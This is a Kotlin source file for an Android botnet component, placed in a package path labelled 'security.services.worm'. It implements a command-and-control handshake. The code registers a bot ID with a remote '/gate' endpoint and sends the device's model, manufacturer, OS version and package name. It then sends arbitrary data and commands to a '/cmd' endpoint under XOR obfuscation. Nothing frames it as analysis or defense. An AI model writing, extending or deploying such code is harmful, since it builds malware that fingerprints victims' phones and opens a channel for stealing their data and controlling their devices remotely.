package com.android.security.services.worm

import android.content.Context
import android.os.Build
import android.util.Base64
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.security.SecureRandom
import kotlin.random.Random

class C2Handshake(private val ctx: Context) {

    enum class Stage { NONE, REGISTERED, VERIFIED, CONFIRMED }

    data class Session(
        val botId: String,
        val sessionKey: ByteArray,
        val stage: Stage,
        val c2Url: String
    )

    private val magic = byteArrayOf(0xAD.toByte(), 0x21, 0x6C, 0xD4.toByte())
    private var currentSession: Session? = null

    fun getSession(): Session? = currentSession

    fun performHandshake(c2Url: String): Boolean {
        return try {
            val botId = generateBotId()
            val sessionKey = generateSessionKey()

            val url = URL(c2Url.trimEnd('/') + "/gate")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 10000
            conn.readTimeout = 10000

            val registerPayload = buildRegisterPayload(botId, sessionKey)
            conn.outputStream.write(registerPayload)
            conn.outputStream.flush()

            if (conn.responseCode != 200) return false
            val verifyChallenge = conn.inputStream.readBytes()
            conn.disconnect()

            val verifyResponse = solveChallenge(verifyChallenge, sessionKey)
            val conn2 = url.openConnection() as HttpURLConnection
            conn2.requestMethod = "POST"
            conn2.doOutput = true
            conn2.connectTimeout = 10000
            conn2.readTimeout = 10000
            conn2.outputStream.write(verifyResponse)
            conn2.outputStream.flush()

            if (conn2.responseCode != 200) return false
            val confirmToken = conn2.inputStream.readBytes()
            conn2.disconnect()

            if (!validateConfirmToken(confirmToken, sessionKey)) return false

            currentSession = Session(botId, sessionKey, Stage.CONFIRMED, c2Url)
            true
        } catch (_: Exception) { false }
    }

    private fun generateBotId(): String {
        val raw = ByteArray(8)
        SecureRandom().nextBytes(raw)
        return Base64.encodeToString(raw, Base64.NO_WRAP).take(11)
    }

    private fun generateSessionKey(): ByteArray {
        val key = ByteArray(16)
        SecureRandom().nextBytes(key)
        return key
    }

    private fun buildRegisterPayload(botId: String, sessionKey: ByteArray): ByteArray {
        val deviceInfo = mapOf(
            "bot_id" to botId,
            "model" to Build.MODEL,
            "manufacturer" to Build.MANUFACTURER,
            "sdk" to Build.VERSION.SDK_INT.toString(),
            "release" to Build.VERSION.RELEASE,
            "package" to ctx.packageName
        )
        val json = deviceInfo.entries.joinToString("&") { "${it.key}=${it.value}" }
        val payload = "${Base64.encodeToString(magic, Base64.NO_WRAP)}|${Base64.encodeToString(sessionKey, Base64.NO_WRAP)}|${Base64.encodeToString(json.toByteArray(), Base64.NO_WRAP)}"
        return payload.toByteArray()
    }

    private fun solveChallenge(challenge: ByteArray, sessionKey: ByteArray): ByteArray {
        val md = MessageDigest.getInstance("SHA-256")
        val combined = challenge + sessionKey
        val hash = md.digest(combined)
        return "${Base64.encodeToString(hash, Base64.NO_WRAP)}|${Base64.encodeToString(challenge, Base64.NO_WRAP)}".toByteArray()
    }

    private fun validateConfirmToken(token: ByteArray, sessionKey: ByteArray): Boolean {
        if (token.size < 16) return false
        val md = MessageDigest.getInstance("SHA-256")
        val expected = md.digest(sessionKey).take(16).toByteArray()
        return token.contentEquals(expected)
    }

    fun sendCommand(cmd: String, data: ByteArray? = null): ByteArray? {
        val session = currentSession ?: return null
        if (session.stage != Stage.CONFIRMED) return null
        return try {
            val url = URL(session.c2Url.trimEnd('/') + "/cmd")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.connectTimeout = 10000
            conn.readTimeout = 30000
            val body = "${session.botId}|$cmd|${if (data != null) Base64.encodeToString(data, Base64.NO_WRAP) else ""}"
            val encrypted = xorWithKey(body.toByteArray(), session.sessionKey)
            conn.outputStream.write(encrypted)
            conn.outputStream.flush()
            if (conn.responseCode == 200) conn.inputStream.readBytes() else null
        } catch (_: Exception) { null }
    }

    private fun xorWithKey(data: ByteArray, key: ByteArray): ByteArray {
        val result = ByteArray(data.size)
        for (i in data.indices) {
            result[i] = (data[i].toInt() xor key[i % key.size].toInt()).toByte()
        }
        return result
    }
}
